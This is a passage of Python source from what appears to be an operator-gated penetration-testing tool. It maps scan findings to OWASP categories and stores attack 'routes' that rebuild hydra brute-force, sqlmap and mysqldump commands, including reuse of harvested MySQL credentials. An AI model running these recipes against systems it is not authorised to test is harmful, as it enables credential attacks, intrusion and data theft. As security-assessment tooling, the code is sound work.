    plan = propose_next_actions(state, approved_targets=approved_targets, limit=limit)
    if not plan:
        return "Next actions: (none suggested from current evidence)"
    lines = ["Next CONFIRM / follow-up options (open routes first; gated probes are not auto-run):"]
    idx = 1
    for item in plan:
        tool = item.get("tool", "?")
        gate = item.get("gate", "confirm")
        note = item.get("note", "")
        cmd = item.get("command", "")
        if cmd:
            lines.append(f"{idx}. [{gate}] `{cmd}` — {note}")
            idx += 1
        else:
            lines.append(f"- note ({tool}): {note}")
    return "\n".join(lines)


def high_level_remediations(state: SessionState) -> list[str]:
    """Non-exploit remediation bullets grounded in session findings only."""
    tags = _finding_tags(state)
    tips: list[str] = []
    if tags & {"directory_listing", "index_of"}:
        tips.append("Disable directory indexing / Index of / on the web root and sensitive dirs.")
    paths = prioritize_content_paths(state, limit=8)
    interesting = [p for p in paths if _path_interest_score(p) >= 30]
    if interesting:
        sample = ", ".join(interesting[:5])
        tips.append(f"Review authz and exposure for discovered paths ({sample}).")
    if "tls_review" in tags:
        tips.append("Harden TLS per sslscan notes (disable legacy protocols/ciphers if any remain).")
    if "nikto_hits" in tags:
        tips.append("Triage nikto notables (misconfig / interesting files) and remove unused endpoints.")
    if "nuclei_hits" in tags:
        tips.append("Patch or mitigate nuclei template matches; re-scan after fixes.")
    if path_looks_like_login(" ".join(paths)) or any(path_looks_like_login(p) for p in paths):
        tips.append("Protect login endpoints (rate-limit, MFA, lockout); defer bruteforce until form confirmed.")
    if "http_alt_ports" in tags:
        tips.append("Review alternate HTTP listeners (e.g. :8080) — restrict exposure or terminate TLS consistently.")
    if "ftp_service" in tags:
        tips.append("Disable anonymous FTP; prefer SFTP/FTPS; remove unused FTP listeners.")
    if "redis_service" in tags or "redis_unauth" in tags:
        tips.append("Bind Redis to localhost/VPN; require AUTH; disable dangerous commands; never expose 6379 publicly.")
    if "mysql_service" in tags:
        tips.append("Do not expose MySQL to the internet; bind to localhost/VPN; rotate DB creds if configs were listable.")
    if "cookie_flags" in tags or "missing_httponly" in tags:
        tips.append("Set HttpOnly (and Secure/SameSite) on session cookies to reduce XSS session theft risk.")
    if not tips and tags & {"open_ports", "web_fingerprint"}:
        tips.append("Continue evidence-based validation; no high-confidence misconfig remediations yet.")
    return tips[:8]


def owasp_mapped_findings(state: SessionState) -> list[dict[str, str]]:
    """Map session evidence to OWASP Top 10-style categories (no exploit payloads).

    Each entry: id, name, severity (info/low/medium/high), evidence, vector, remediation.
    Only includes categories with grounded session evidence. Dedupes overlapping
    Index-Of / nikto indexing rows and collapses catch-all A01 when Basic-auth
    already covers the same path under A07.
    """
    tags = _finding_tags(state)
    paths = prioritize_content_paths(state, limit=8)
    rows: list[dict[str, str]] = []

    def add(
        owasp_id: str,
        name: str,
        severity: str,
        evidence: str,
        remediation: str,
        vector: str = "",
    ) -> None:
        rows.append(
            {
                "id": owasp_id,
                "name": name,
                "severity": severity,
                "evidence": evidence[:220],
                "vector": (vector or "")[:220],
                "remediation": remediation[:220],
            }
        )

    has_index_row = False
    if tags & {"directory_listing", "index_of"}:
        note = (
            _finding_note(state, "directory_listing")
            or _finding_note(state, "index_of")
            or "Index of / / directory listing observed"
        )
        add(
            "A05",
            "Security Misconfiguration",
            "medium",
            note,
            "Disable directory indexing; deny listing of sensitive directories; review default pages.",
            vector="Browse Index of / to discover backup files, configs, or app paths for further access attempts.",
        )
        has_index_row = True
    adminish = [
        p
        for p in paths
        if path_triage_family(p) in {"admin", "edit", "upload", "vcs", "secrets", "backup"}
    ]
    # Catch-all auth prefixes (many identical 401/size hits) are not distinct A01 apps.
    # When Basic-auth is already mapped to A07, skip the weak A01 catch-all duplicate.
    if adminish and "auth_catchall" not in tags:
        add(
            "A01",
            "Broken Access Control",
            "medium" if any(path_triage_family(p) in {"admin", "edit", "vcs"} for p in adminish) else "low",
            "Interesting paths: " + ", ".join(adminish[:6]),
            "Enforce authz on sensitive paths; remove unused editors/uploads; block VCS/backup exposure.",
            vector="Request sensitive paths directly; test for missing authz or IDOR once a session exists.",
        )
    elif adminish and "auth_catchall" in tags and "basic_auth" not in tags and "auth_required" not in tags:
        add(
            "A01",
            "Broken Access Control",
            "low",
            "Auth-protected path (catch-all collapsed): " + ", ".join(adminish[:2]),
            "Confirm whether the 401 covers a real resource or a prefix location; tighten the location match.",
            vector="Treat catch-all 401 as one realm; probe the representative path, not every wordlist ghost.",
        )
    if "auth_catchall" in tags:
        add(
            "A05",
            "Security Misconfiguration",
            "medium",
            _finding_note(state, "auth_catchall")
            or "Identical status/size responses across many wordlist paths (catch-all auth/prefix)",
            "Narrow nginx/Apache location auth to real resources; avoid prefix catch-alls that 401 every /edit* guess.",
            vector="Wordlist noise exaggerates attack surface; map one real location block instead.",
        )
    loginish = [p for p in paths if path_looks_like_login(p) or path_triage_family(p) == "login"]
    if loginish or "login_form" in tags or "login_candidate" in tags or "basic_auth" in tags:
        auth_note = (
            _finding_note(state, "basic_auth")
            or _finding_note(state, "login_candidate")
            or _finding_note(state, "login_form")
            or ""
        )
        evidence = (
            ("Login-like paths: " + ", ".join(loginish[:5]))
            if loginish
            else (auth_note or "auth challenge / login_form noted")
        )
        # Fold catch-all representative into A07 evidence when Basic covers it.
        if "auth_catchall" in tags and "basic_auth" in tags:
            rep = ", ".join(adminish[:2]) if adminish else ""
            if rep and rep not in evidence:
                evidence = f"{evidence}; catch-all representative {rep}"
        add(
            "A07",
            "Identification and Authentication Failures",
            "medium" if "basic_auth" in tags else "low",
            evidence,
            "Rate-limit and lock out; MFA where possible; rotate defaults; avoid long-lived Basic realms on editors.",
            vector="Credential stuffing / Basic-auth probing against the known path (CONFIRM-gated; no secrets in reports).",
        )
    if "access_proof" in tags or "auth_access_proof" in tags or "admin_access_proven" in tags:
        # Prefer auth-specific proof for A07 — not CSRF/XSS notes.
        auth_ev = _finding_note(state, "admin_access_proven") or _finding_note(
            state, "auth_access_proof"
        )
        if not auth_ev:
            for item in state.findings:
                if str(item.get("tag", "")).lower() != "access_proof":
                    continue
                note = str(item.get("note", "")).strip()
                if any(
                    tok in note.lower()
                    for tok in ("hydra", "auth", "login", "credential", "admin access")
                ):
                    auth_ev = note
                    break
        if auth_ev:
            add(
                "A07",
                "Identification and Authentication Failures",
                "critical" if "admin_access_proven" in tags else "high",
                auth_ev,
                "Invalidate exposed credentials; enforce MFA; audit auth logs; patch the reachable surface.",
                vector="Proven auth success means an attacker with the same vector can reuse the open route.",
            )
    # Prefer csrf_exploited (takeover) over surface-only csrf_confirmed — avoid double A01.
    if "csrf_exploited" not in tags and (
        "csrf_confirmed" in tags
        or any(
            str(r.get("vector", "")).lower() == "csrf"
            and str(r.get("status", "")).lower() == "proven"
            for r in state.routes
        )
    ):
        csrf_ev = _finding_note(state, "csrf_confirmed") or next(
            (
                str(i.get("note", "")).strip()
                for i in state.findings
                if str(i.get("tag", "")).lower() == "access_proof"
                and "csrf" in str(i.get("note", "")).lower()
            ),
            "CSRF surface confirmed (form without anti-CSRF token)",
        )
        add(
            "A01",
            "Broken Access Control",
            "medium",
            csrf_ev,
            "Require anti-CSRF tokens (and SameSite cookies) on state-changing forms; reject missing/invalid tokens.",
            vector="Cross-site form post without a CSRF token can change victim account state.",
        )
    if "xss_confirmed" in tags or any(
        str(r.get("vector", "")).lower() == "xss" and str(r.get("status", "")).lower() == "proven"
        for r in state.routes
    ):
        xss_ev = _finding_note(state, "xss_confirmed") or next(
            (
                str(i.get("note", "")).strip()
                for i in state.findings
                if str(i.get("tag", "")).lower() == "access_proof"
                and ("xss" in str(i.get("note", "")).lower() or "reflected" in str(i.get("note", "")).lower())
            ),
            "Reflected XSS canary confirmed",
        )
        add(
            "A03",
            "Injection",
            "high",
            xss_ev,
            "Context-encode output; enable CSP; set HttpOnly on session cookies.",
            vector="Reflected input without encoding can execute script in a victim browser.",
        )
    sqli_note = (
        _finding_note(state, "sqli_dumped")
        or _finding_note(state, "data_exfil")
        or _finding_note(state, "sqli_confirmed")
        or _finding_note(state, "sql_injection")
        or (
            _finding_note(state, "sqlmap_hypothesis")
            if "sqli_dumped" not in tags and "sqli_confirmed" not in tags
            else ""
        )
    )
    # Do not invent a critical SQLi dump row from CMDi/RCE access_proof notes.
    if sqli_note and any(
        tok in sqli_note.lower() for tok in ("cmdi", "command injection", "webshell rce")
    ):
        sqli_note = _finding_note(state, "sqlmap_hypothesis") or ""
    if tags & {
        "sqli",
        "sql_injection",
        "injection",
        "sqlmap_hypothesis",
        "error_based_sqli",
        "blind_sqli",
        "sqli_dumped",
        "sqli_confirmed",
    } or sqli_note:
        dumped = "sqli_dumped" in tags and bool(_finding_note(state, "sqli_dumped"))
        add(
            "A03",
            "Injection",
            "critical" if dumped else ("high" if "sqli_confirmed" in tags else "medium"),
            sqli_note or "Injection hypothesis present in session evidence",
            "Parameterized queries; input validation; least-privilege DB accounts; re-test after fix.",
            vector=(
                "Authenticated SQLi yielded data extraction (hashes/usernames redacted in card)."
                if dumped
                else "Crafted input on the suspected parameter (validation only; no payloads echoed in the card)."
            ),
        )
    if tags & {"cmdi_rce", "webshell_rce", "rce_proof"}:
        rce_ev = (
            _finding_note(state, "rce_proof")
            or _finding_note(state, "cmdi_rce")
            or _finding_note(state, "webshell_rce")
            or "Remote code execution proven"
        )
        add(
            "A03",
            "Injection",
            "critical",
            rce_ev,
            "Disable shell metacharacters in inputs; use allowlists; sandbox command execution; remove upload-exec paths.",
            vector="Command injection or webshell upload executed host commands (RCE proof captured).",
        )
    if "webshell_path" in tags:
        add(
            "A01",
            "Broken Access Control",
            "critical",
            _finding_note(state, "webshell_path") or "Webshell planted on target",
            "Block executable uploads; store uploads outside webroot; scan/remove planted shells; enforce authz.",
            vector="Unauthenticated or low-priv upload wrote an executable webshell under the webroot.",
        )
    if "csrf_exploited" in tags:
        add(
            "A01",
            "Broken Access Control",
            "high",
            _finding_note(state, "csrf_exploited") or "CSRF account takeover proven",
            "Require anti-CSRF tokens (and SameSite cookies) on state-changing forms; reject missing/invalid tokens.",
            vector="Cross-site request changed victim password / account state without a CSRF token.",
        )
    tls_note = _finding_note(state, "tls_review")
    if tls_note:
        lowered = tls_note.lower()
        # Only treat legacy protocols as weak when explicitly enabled (not "SSLv2 disabled").
        weak = any(
            re.search(rf"(?i)\b{re.escape(proto)}\b\s+enabled\b", lowered)
            for proto in ("sslv2", "sslv3", "tlsv1.0", "tlsv1.1")
        ) or any(marker in lowered for marker in ("weak", "expired", "self-signed"))
        add(
            "A02",
            "Cryptographic Failures",
            "medium" if weak else "info",
            tls_note,
            "Disable legacy protocols/ciphers; prefer TLS 1.2+; renew/replace weak certificates.",
            vector="Downgrade / weak-cipher negotiation if legacy protocols are enabled (sslscan evidence only).",
        )
    elif "tls_ports" in tags or "tls_alt_ports" in tags:
        add(
            "A02",
            "Cryptographic Failures",
            "info",
            "TLS-capable ports open: "
            + (
                _finding_note(state, "tls_ports")
                or _finding_note(state, "tls_alt_ports")
                or "present"
            ),
            "Run sslscan (CONFIRM) to validate protocol/cipher posture before claiming TLS issues.",
            vector="TLS listeners expand crypto review surface (443/8443/alt HTTPS).",
        )
    nikto = _finding_note(state, "nikto_hits")
    if nikto and not (has_index_row and _nikto_note_is_directory_indexing_only(nikto)):
        add(
            "A05",
            "Security Misconfiguration",
            "low",
            "nikto: " + nikto,
            "Triage nikto notables; remove unused endpoints and tighten server headers/defaults.",
            vector="Known misconfig fingerprints from nikto notables (no automated exploit).",
        )
    nuclei = _finding_note(state, "nuclei_hits")
    if nuclei:
        hit_lines = [h.strip() for h in nuclei.split(";") if h.strip()]
        fingerprints, others = _partition_nuclei_hits(hit_lines)
        if fingerprints:
            add(
                "A06",
                "Vulnerable and Outdated Components",
                "low",
                "nuclei fingerprint/version (not confirmed RCE): "
                + "; ".join(fingerprints)[:200],
                "Treat as exposure/version signal only; confirm with an exploit oracle before claiming RCE.",
                vector=(
                    "Template matched product/version strings (e.g. WebLogic LoginForm) "
                    "— not IIOP/RCE proof."
                ),
            )
        if others:
            sev = (
                "high"
                if "rce_proof" in tags
                and any(
                    "nuclei" in str(i.get("note", "")).lower()
                    for i in state.findings
                    if str(i.get("tag", "")).lower() == "rce_proof"
                )
                else "medium"
            )
            label = (
                "nuclei RCE oracle: "
                if sev == "high"
                else "nuclei template match (unconfirmed without oracle): "
            )
            add(
                "A06",
                "Vulnerable and Outdated Components",
                sev,
                label + "; ".join(others)[:200],
                "Patch or mitigate matched components; re-scan after fixes (no exploit payloads here).",
                vector=(
                    "Execution oracle evidenced — treat as confirmed RCE impact."
                    if sev == "high"
                    else "Template match indicates a known issue class — not confirmed RCE without oracle."
                ),
            )
        elif not fingerprints:
            add(
                "A06",
                "Vulnerable and Outdated Components",
                "medium",
                "nuclei: " + nuclei,
                "Patch or mitigate matched components; re-scan after fixes (no exploit payloads here).",
                vector="Template match indicates a known issue class — patch before deeper exploitation.",
            )
    if "http_alt_ports" in tags or "http_alt_needs_https" in tags or "tls_alt_ports" in tags:
        alt_bits = [
            _finding_note(state, "http_alt_ports"),
            _finding_note(state, "http_alt_needs_https"),
            _finding_note(state, "tls_alt_ports"),
            _finding_note(state, "http_alt_fingerprint"),
        ]
        evidence = "; ".join(b for b in alt_bits if b) or "Alternate web ports open"
        add(
            "A05",
            "Security Misconfiguration",
            "medium" if "http_alt_needs_https" in tags else "low",
            evidence,
            "Fingerprint alt ports over the correct scheme (HTTPS on :8080/:8443); restrict exposure; terminate TLS consistently.",
            vector="Secondary listeners often host admin apps or weaker configs than :443.",
        )
    sec_hdr = _finding_note(state, "security_headers")
    if sec_hdr and "missing " in sec_hdr.lower():
        add(
            "A05",
            "Security Misconfiguration",
            "low",
            sec_hdr,
            "Set HSTS, X-Frame-Options (or CSP frame-ancestors), CSP, X-Content-Type-Options, and Referrer-Policy.",
            vector="Missing browser security headers increase clickjacking / mixed-content / MIME-sniff risk.",
        )
    if tags & {"cookie_flags", "missing_httponly"}:
        note = (
            _finding_note(state, "missing_httponly")
            or _finding_note(state, "cookie_flags")
            or "Session cookie hardening issue evidenced"
        )
        add(
            "A07",
            "Identification and Authentication Failures",
            "medium",
            note,
            "Set HttpOnly (and Secure + SameSite) on session cookies; avoid exposing tokens to JavaScript.",
            vector=(
                "If XSS exists, missing HttpOnly lets scripted pages read the session cookie "
                "(theoretical; no XSS payload in this card)."
            ),
        )
    if "ftp_service" in tags:
        add(
            "A05",
            "Security Misconfiguration",
            "medium",
            _finding_note(state, "ftp_service") or "FTP listener observed open",
            "Disable anonymous FTP; prefer SFTP; restrict FTP to management networks.",
            vector="Anonymous or weak FTP can expose files; confirm with gated ftp-anon check only.",
        )
    if "redis_service" in tags or "redis_unauth" in tags:
        add(
            "A05",
            "Security Misconfiguration",
            "high" if "redis_unauth" in tags or "access_proof" in tags else "medium",
            _finding_note(state, "redis_unauth")
            or _finding_note(state, "redis_service")
            or "Redis listener observed",
            "Require Redis AUTH; bind to private interfaces; disable CONFIG/FLUSHALL for untrusted nets.",
            vector="Unauthenticated Redis can leak data via KEYS/INFO; CONFIRM-gated dump recipes apply (R2).",
        )
    if "mysql_service" in tags:
        add(
            "A01",
            "Broken Access Control",
            "medium" if "mysql_dump" in tags or "access_proof" in tags else "low",
            _finding_note(state, "mysql_dump")
            or _finding_note(state, "mysql_service")
            or "MySQL listener observed",
            "Bind DB to localhost/private net; require strong auth; restrict 3306 to management nets.",
            vector="External 3306 enables hydra + mysqldump under CONFIRM when campaigning (R2).",
        )
    # Severity-first for operator skim (stable within same severity by id).
    rank = {"high": 0, "medium": 1, "low": 2, "info": 3}
    rows.sort(key=lambda r: (rank.get(str(r.get("severity", "")).lower(), 9), str(r.get("id", ""))))
    return rows[:10]


def _nikto_note_is_directory_indexing_only(note: str) -> bool:
    """True when nikto notables are only Index-Of / directory indexing (already A05)."""
    text = (note or "").strip()
    if not text:
        return False
    lowered = text.lower()
    if not any(
        marker in lowered
        for marker in ("directory indexing", "directory listing", "index of", "750500")
    ):
        return False
    # Strip common indexing fingerprints; anything substantive left → keep nikto row.
    cleaned = re.sub(
        r"(?i)\[?\d*\]?\s*/?:?\s*directory indexing found\.?",
        " ",
        text,
    )
    cleaned = re.sub(r"(?i)directory indexing\s*/\s*listing indicated", " ", cleaned)
    cleaned = re.sub(r"(?i)nikto:\s*", " ", cleaned)
    cleaned = re.sub(r"\s+", " ", cleaned).strip(" :;-")
    return len(cleaned) < 8


def _text_shows_missing_httponly(text: str) -> bool:
    """True when tool output evidences missing HttpOnly on cookies/session tokens."""
    lowered = (text or "").lower()
    if not lowered:
        return False
    if "httponly" in lowered and any(
        m in lowered for m in ("missing", "not set", "without", "doesn't", "does not", "absent")
    ):
        return True
    if "cookie" in lowered and "httponly" in lowered and "missing" in lowered:
        return True
    # Common nikto phrasing variants.
    if re.search(r"(?i)cookie[^\n]{0,80}httponly", lowered) and re.search(
        r"(?i)(?:not|n't|without|missing)", lowered
    ):
        return True
    return False


def format_owasp_section(state: SessionState) -> str:
    """Assessment-card OWASP section (severity + remediations, no payloads).

    Receipt rule: only rows with a non-empty evidence string from session findings.
    """
    rows = [
        row
        for row in owasp_mapped_findings(state)
        if str(row.get("evidence", "")).strip()
        and str(row.get("evidence", "")).strip().lower()
        not in {"unknown", "n/a", "none", "(none)"}
    ]
    if not rows:
        return (
            "OWASP-mapped findings: (insufficient evidence yet — continue recon/validation; "
            "no invented vulns)"
        )
    lines = ["OWASP-mapped findings (evidence-backed / receipt-grounded; no exploit payloads):"]
    for row in rows:
        lines.append(
            f"- {row['id']} {row['name']} [{row['severity']}]: {row['evidence']}"
        )
        vector = str(row.get("vector", "")).strip()
        if vector:
            lines.append(f"  Theoretical vector: {vector}")
        lines.append(f"  Remediation: {row['remediation']}")
    return "\n".join(lines)


def format_exploitation_results(state: SessionState) -> str:
    """Stage 2 exploitation results block for the assessment card."""
    tags = _finding_tags(state)
    lines = ["Exploitation results (Stage 2 — evidence; raw secrets allowed):"]
    raw_proofs: list[str] = []
    for item in state.findings:
        if str(item.get("tag", "")).lower() != "access_proof":
            continue
        note = str(item.get("note", "")).strip()
        if not note:
            continue
        # N7: nuclei/ZAP alone never render as access_proof card lines.
        if re.search(r"(?i)\b(?:nuclei|zap|zaproxy)\b", note) and not (
            stamp_note_has_access_oracle(note)
        ):
            continue
        raw_proofs.append(note)
    ordered_proofs = sort_access_proof_notes(raw_proofs)
    if ordered_proofs:
        for note in ordered_proofs[:6]:
            lines.append(f"- access_proof: {note[:220]}")
    else:
        lines.append("- (no access_proof yet — continue CONFIRM-gated Stage 2 recipes)")
    # Optional N7 labels from findings metadata tags (never change Access order).
    meta = format_optional_report_labels(
        proof_level=_finding_note(state, "proof_level") or None,
        business_impact=_finding_note(state, "business_impact") or None,
        business_impact_rationale=_finding_note(state, "business_impact_rationale")
        or None,
    )
    if meta:
        lines.append(f"- report labels: {meta}")
    fp = _finding_note(state, "nuclei_fingerprint")
    if fp:
        lines.append(
            f"- nuclei fingerprint/version (not confirmed RCE): {fp[:200]}"
        )
    zap = _finding_note(state, "zap_alerts")
    if zap:
        lines.append(
            f"- ZAP alerts (not access_proof / foothold): {zap[:200]}"
        )
    # Offensive engine impact proofs.
    for tag, label in (
        ("admin_access_proven", "Admin/authenticated session proven"),
        ("sqli_dumped", "SQLi data dump"),
        ("lfi_proven", "Local file inclusion / file read"),
        ("data_exfil", "Exfiltrated data summary"),
        ("cmdi_rce", "Command injection RCE"),
        ("webshell_rce", "Webshell RCE"),
        ("webshell_path", "Webshell path"),
        ("rce_proof", "RCE command output"),
        ("xss_exploited", "XSS session-steal surface"),
        ("xss_session_steal_poc", "XSS session-steal PoC"),
        ("csrf_exploited", "CSRF account takeover"),
        ("xss_confirmed", "XSS confirmed (blazar-probe)"),
        ("csrf_confirmed", "CSRF confirmed (blazar-probe)"),
        ("xss_tested", "XSS module probed"),
        ("csrf_tested", "CSRF module probed"),
    ):
        if tag not in tags:
            continue
        note = _finding_note(state, tag)
        if not note:
            # Skip empty placeholder tags (e.g. accidental sqli_dumped with no note).
            continue
        if any(note[:40].lower() in p.lower() for p in ordered_proofs):
            continue
        lines.append(f"- {label}: {note[:200]}")
    attempted: list[str] = []
    for tag, label in (
        ("hydra_basic_done", "hydra Basic-auth attempted"),
        ("hydra_form_done", "hydra form-auth attempted"),
        ("hydra_ssh_done", "hydra SSH attempted"),
        ("sqlmap_done", "sqlmap attempted"),
        ("sqlmap_negative", "sqlmap negative"),
        ("sqlmap_inconclusive", "sqlmap inconclusive (timeout/truncated)"),
        ("hydra_attempted", "hydra attempted (no login)"),
        ("login_attack_done", "blazar-attack login attempted"),
        ("sqli_attack_done", "blazar-attack sqli attempted"),
        ("cmdi_attack_done", "blazar-attack cmdi attempted"),
        ("upload_attack_done", "blazar-attack upload attempted"),
    ):
        if tag in tags:
            attempted.append(label)
    if attempted:
        lines.append("- attempts: " + ", ".join(attempted))
    return "\n".join(lines)


def route_identity_key(host: str, path: str, vector: str) -> str:
    """Stable dedupe key for a Stage 3 route card."""
    h = (host or "").strip().lower()
    p = _normalize_content_path(path) or (path or "").strip() or "/"
    v = (vector or "").strip().lower()
    return f"{h}|{p}|{v}"


def upsert_route(
    state: SessionState,
    *,
    host: str,
    path: str = "/",
    vector: str,
    tool: str = "",
    command: str = "",
    status: str = "open",
    confidence: str = "medium",
    evidence_id: str = "",
    note: str = "",
) -> dict[str, Any]:
    """Insert or update a CONFIRM-ready exploitation route (no secrets in notes).

    Recipe argv is stored intact (hydra ``^PASS^`` placeholders must survive).
    Notes are still secret-scrubbed for cards/memory displays.
    """
    host_clean = (host or "").strip()
    path_clean = _normalize_content_path(path) or (path or "").strip() or "/"
    vector_clean = (vector or "").strip().lower()
    if vector_clean not in ROUTE_VECTORS:
        vector_clean = "exploit_signal"
    status_clean = (status or "open").strip().lower()
    if status_clean not in ROUTE_STATUSES:
        status_clean = "open"
    # Do NOT redact recipe argv — redact_secrets would turn password=^PASS^ into
    # password=<redacted> and break Stage 3 retries / proven-route matching.
    cmd_clean = " ".join((command or "").split())
    note_clean = " ".join(redact_secrets(note or "").split())[:240]
    key = route_identity_key(host_clean, path_clean, vector_clean)
    for item in state.routes:
        existing_key = route_identity_key(
            str(item.get("host", "")),
            str(item.get("path", "")),
            str(item.get("vector", "")),
        )
        if existing_key != key:
            continue
        # Upgrade status: closed < attempted < open < proven
        rank = {"closed": 0, "attempted": 1, "open": 2, "proven": 3}
        old = str(item.get("status", "open")).lower()
        if rank.get(status_clean, 0) >= rank.get(old, 0):
            item["status"] = status_clean
        if cmd_clean:
            item["command"] = cmd_clean
        if tool:
            item["tool"] = tool
        if evidence_id:
            item["evidence_id"] = evidence_id
        # Preserve an existing specific note — do not overwrite with a different
        # global access_proof (Natas multi-proof sync bled webshell notes onto CMDi).
        if note_clean:
            prev = str(item.get("note", "") or "").strip()
            if not prev or prev == note_clean:
                item["note"] = note_clean
        if confidence:
            item["confidence"] = confidence
        return item
    route: dict[str, Any] = {
        "id": f"route-{len(state.routes) + 1:03d}",
        "host": host_clean,
        "path": path_clean,
        "vector": vector_clean,
        "tool": (tool or "").strip(),
        "command": cmd_clean,
        "status": status_clean,
        "confidence": (confidence or "medium").strip().lower(),
        "evidence_id": evidence_id,
        "note": note_clean,
    }
    state.routes.append(route)
    return route


def list_open_routes(
    state: SessionState,
    *,
    statuses: Iterable[str] | None = None,
    limit: int = 12,
) -> list[dict[str, Any]]:
    """Routes worth re-offering (default: open / proven / attempted)."""
    allowed = {
        str(s).strip().lower()
        for s in (statuses if statuses is not None else ("open", "proven", "attempted"))
        if str(s).strip()
    }
    out: list[dict[str, Any]] = []
    for item in state.routes:
        if str(item.get("status", "")).lower() not in allowed:
            continue
        out.append(item)
        if len(out) >= limit:
            break
    # Prefer proven, then open, then attempted; web auth before SSH (classic pivot).
    rank = {"proven": 0, "open": 1, "attempted": 2, "closed": 3}
    vector_rank = {
        "basic_auth": 0,
        "form_auth": 1,
        "sqli": 2,
        "path_nuclei": 3,
        "ftp_anon": 4,
        "redis_info": 5,
        "version_lookup": 6,
        "content_discovery": 7,
        "auth_catchall": 8,
        "ssh_auth": 9,
        "exploit_signal": 10,
    }
    out.sort(
        key=lambda r: (
            rank.get(str(r.get("status", "")).lower(), 9),
            vector_rank.get(str(r.get("vector", "")).lower(), 9),
            str(r.get("id", "")),
        )
    )
    return out[:limit]


def format_open_routes_section(
    state: SessionState,
    *,
    limit: int = 8,
) -> str:
    """Stage 3 open-routes block for assessment cards and operator list."""
    routes = list_open_routes(state, limit=limit)
    lines = ["Open routes (Stage 3 — CONFIRM to retry; no implants/C2):"]
    if not routes:
        lines.append("- (none yet — Stage 2 evidence will seed routes)")
        return "\n".join(lines)
    for idx, route in enumerate(routes, 1):
        status = route.get("status", "open")
        vector = route.get("vector", "?")
        path = route.get("path", "/")
        host = route.get("host", "?")
        tool = route.get("tool", "")
        cmd = route.get("command", "")
        note = route.get("note", "")
        head = f"{idx}. [{status}] {vector} {host}{path}"
        if tool:
            head += f" via {tool}"
        lines.append(head)
        if cmd:
            lines.append(f"   `{cmd}`")
        if note:
            lines.append(f"   — {note[:180]}")
    lines.append("Operator: type `routes` to list, or `retry route N` to CONFIRM that recipe.")
    return "\n".join(lines)


def next_open_route_command(
    state: SessionState,
    *,
    approved_targets: Iterable[str] | None = None,
) -> str | None:
    """Next CONFIRM-ready route command; prefers proven, then open (skips identical already-run unless proven)."""
    host = primary_assessment_target(approved_targets or ()) or ""
    already = {" ".join(cmd.split()) for cmd in state.executed_commands}
    # Prefer open/attempted over proven during Stage 2 walks (proven is re-tried
    # via operator `retry route N`, not auto-reoffer mid-loop).
    candidates = list(list_open_routes(state, limit=16))
    candidates.sort(
        key=lambda r: {"open": 0, "attempted": 1, "proven": 2}.get(
            str(r.get("status", "")).lower(), 3
        )
    )
    for route in candidates:
        cmd = rebuild_route_command(route, state=state) or str(route.get("command", "")).strip()
        if not cmd:
            continue
        if host and str(route.get("host", "")).lower() not in {host.lower(), ""}:
            # Still allow if route host matches an approved asset name loosely.
            route_host = str(route.get("host", "")).strip().lower()
            approved_lower = {str(a).strip().lower() for a in (approved_targets or ()) if str(a).strip()}
            if route_host and route_host not in approved_lower and host.lower() != route_host:
                continue
        key = " ".join(cmd.split())
        status = str(route.get("status", "")).lower()
        # Skip already-run recipes during walks (operator uses `retry route N` to re-fire).
        if key in already:
            continue
        if status not in {"open", "proven", "attempted"}:
            continue
        # Mid-walk: skip proven when any unused open/attempted recipe remains.
        if status == "proven":
            has_unused_open = False
            for other in candidates:
                ost = str(other.get("status", "")).lower()
                if ost not in {"open", "attempted"}:
                    continue
                ocmd = rebuild_route_command(other, state=state) or str(
                    other.get("command", "")
                ).strip()
                if ocmd and " ".join(ocmd.split()) not in already:
                    has_unused_open = True
                    break
            if has_unused_open:
                continue
        return cmd
    return None


def rebuild_route_command(
    route: Mapping[str, Any],
    *,
    state: SessionState | None = None,
    approved_targets: Iterable[str] | None = None,
) -> str:
    """Rebuild a Stage 3 route recipe from vector/path/host (picks up live wordlist env).

    Hydra routes always go through ``build_hydra_*`` so ``HYDRA_*_WORDLIST`` and
    ``-I`` apply on ``retry route N`` even when the stored command is stale.
    Web nuclei/sqlmap rebuilds preserve operator ``host:port`` authority.
    """
    vector = str(route.get("vector", "")).strip().lower()
    host = str(route.get("host", "")).strip()
    path = str(route.get("path", "/") or "/")
    tool = str(route.get("tool", "")).strip().lower()
    stored = str(route.get("command", "")).strip()
    if not host:
        return stored
    prefer_https = _prefer_https(state) if state is not None else True
    stored_port = ""
    port_m = re.search(r"(?:^|\s)-s\s+(\d{1,5})\b", stored)
    if port_m:
        stored_port = port_m.group(1)
    # Prefer authority (host:port) from stored URL or approved operator origin.
    authority = host
    scheme_pref = "https" if prefer_https else "http"
    url_m = re.search(r"(https?)://([^/\s]+)", stored, re.I)
    if url_m:
        scheme_pref = url_m.group(1).lower()
        authority = url_m.group(2)
    elif approved_targets:
        sch, auth = assessment_http_authority(approved_targets, state)
        if auth:
            scheme_pref = sch
            authority = auth
            if not stored_port and ":" in auth:
                stored_port = auth.rsplit(":", 1)[-1]
    if vector == "basic_auth" or (tool == "hydra" and ("https-get" in stored or "http-get" in stored)):
        use_https = prefer_https
        if "http-get" in stored and "https-get" not in stored:
            use_https = False
        auth_host, auth_port = _authority_host_port(authority)
        return build_hydra_http_basic(
            auth_host or host,
            path,
            use_https=use_https,
            port=stored_port or auth_port,
            state=state,
        )
    if vector == "form_auth" or (tool == "hydra" and "http-post-form" in stored):
        auth_host, auth_port = _authority_host_port(authority)
        return build_hydra_http_post_form(
            auth_host or host,
            path,
            port=stored_port or auth_port,
            state=state,
        )
    if vector == "ssh_auth" or (tool == "hydra" and "ssh://" in stored.lower()):
        return build_hydra_ssh(host)
    if vector in {"zap_baseline", "zap_full"} or tool in {"zaproxy", "zap.sh"}:
        origin = f"{scheme_pref}://{authority}".rstrip("/") + "/"
        if vector == "zap_full" or "-quickurl" in stored.lower():
            return build_zap_full(origin)
        return build_zap_baseline(origin)
    if vector == "wpscan" or tool == "wpscan":
        origin = f"{scheme_pref}://{authority}".rstrip("/") + "/"
        return build_wpscan(origin)
    if vector == "mysql_auth" or (tool == "hydra" and re.search(r"(?i)\bmysql\b", stored)):
        return build_hydra_mysql(host)
    if vector == "mysql_dump" or tool == "mysqldump":
        user, password = "root", ""
        cred_note = _finding_note(state, "mysql_creds") if state is not None else ""
        cred_m = re.search(r"login=(\S+)\s+password=(\S+)", cred_note or "")
        if cred_m:
            user, password = cred_m.group(1), cred_m.group(2)
        return build_mysql_dump(host, user=user, password=password)
    if vector == "ftp_anon" or (tool == "nmap" and "ftp-anon" in stored):
        return build_ftp_anon_check(host)
    if vector == "redis_dump" or (
